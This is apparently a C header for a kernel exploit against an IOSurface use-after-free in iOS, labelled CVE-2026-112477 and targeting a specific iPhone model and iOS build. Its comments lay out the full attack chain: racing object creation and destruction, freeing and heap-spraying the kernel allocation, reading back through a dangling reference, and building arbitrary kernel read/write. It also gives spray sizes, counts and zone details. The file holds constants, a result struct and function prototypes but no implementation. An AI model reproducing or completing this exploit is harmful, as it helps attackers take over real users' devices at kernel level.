#ifndef IOSURFACE_UAF_H
#define IOSURFACE_UAF_H

#include <stdint.h>
#include <stdbool.h>

// CVE-2026-112477 — IOSurface UAF Exploit
//
// Converts the confirmed create/destroy race (108,780 anomalies/5s)
// into a controlled UAF → heap spray → kernel R/W primitive.
//
// Attack flow:
//   1. Race create/destroy to get dangling IOSurfaceRef
//   2. Free the backing kernel object (IOSurface kobj ~0x358 bytes → kalloc.1024)
//   3. Spray OSData via IOKit properties at kalloc.1024 size
//   4. Read back through dangling ref → detect reallocation
//   5. Corrupt IOSurface fields via sprayed data → arbitrary R/W
//
// Target: iPhone 17,2 (A18 Pro) / iOS 27.0.1 (24A446) / arm64e + PAC

#define UAF_THREAD_COUNT      4
#define UAF_POOL_SIZE         8
#define UAF_SPRAY_COUNT       512
#define UAF_SPRAY_SIZE        0x380
#define UAF_CANARY            0x4141414142424242ULL
#define UAF_MARKER_OFFSET     0x10
#define UAF_LOG_SIZE          16384
#define UAF_MAX_ATTEMPTS      10
#define UAF_RACE_DURATION_US  800000

// IOSurface-based spray (primary mechanism for type-isolated zones)
// On iOS 27.0.1, IOSurface kobj uses kalloc_type (type-specific zone).
// OSData from IOSurfaceSetValue uses kalloc_data — DIFFERENT zone.
// Only creating new IOSurface objects can reclaim freed IOSurface memory.
#define UAF_SURF_SPRAY_COUNT  512
#define UAF_SPRAY_WIDTH       0x37
#define UAF_SPRAY_HEIGHT      0x38

typedef enum {
    UAF_STAGE_PREFLIGHT  = 0,
    UAF_STAGE_RACE       = 1,
    UAF_STAGE_SPRAY      = 2,
    UAF_STAGE_READBACK   = 3,
    UAF_STAGE_PRIMITIVE  = 4,
} uaf_stage_t;

typedef struct {
    bool     completed;
    bool     success;

    // Stage 1: race results
    bool     dangling_found;
    uint32_t dangling_surface_id;
    int      race_iterations;
    int      id_reuse_count;

    // Stage 2: spray results
    int      spray_count;
    int      spray_hits;

    // Stage 3: readback
    bool     realloc_confirmed;
    uint64_t readback_value;
    int      readback_offset;

    // Stage 4: primitive
    bool     kread_ok;
    bool     kwrite_ok;
    uint64_t test_read_addr;
    uint64_t test_read_value;

    // Timing
    uint64_t total_ms;
    uint64_t race_ms;
    uint64_t spray_ms;
    uint64_t readback_ms;

    // Log
    int      logbuf_len;
    char     logbuf[UAF_LOG_SIZE];
} iosurface_uaf_result_t;

// Stage 1: trigger the race to obtain a dangling IOSurfaceRef.
// Returns true if a dangling reference was captured.
bool iosurface_uaf_trigger(iosurface_uaf_result_t *result);

// Stage 2: after trigger, spray kalloc.1024 with controlled data
// to reclaim the freed IOSurface kernel object.
bool iosurface_uaf_spray(iosurface_uaf_result_t *result);

// Stage 3+4: read back through dangling ref to confirm reallocation,
// then attempt to build a kernel R/W primitive.
bool iosurface_uaf_readwrite(iosurface_uaf_result_t *result);

// Full pipeline: trigger → spray → readwrite.
void iosurface_uaf_run(iosurface_uaf_result_t *result);

#endif
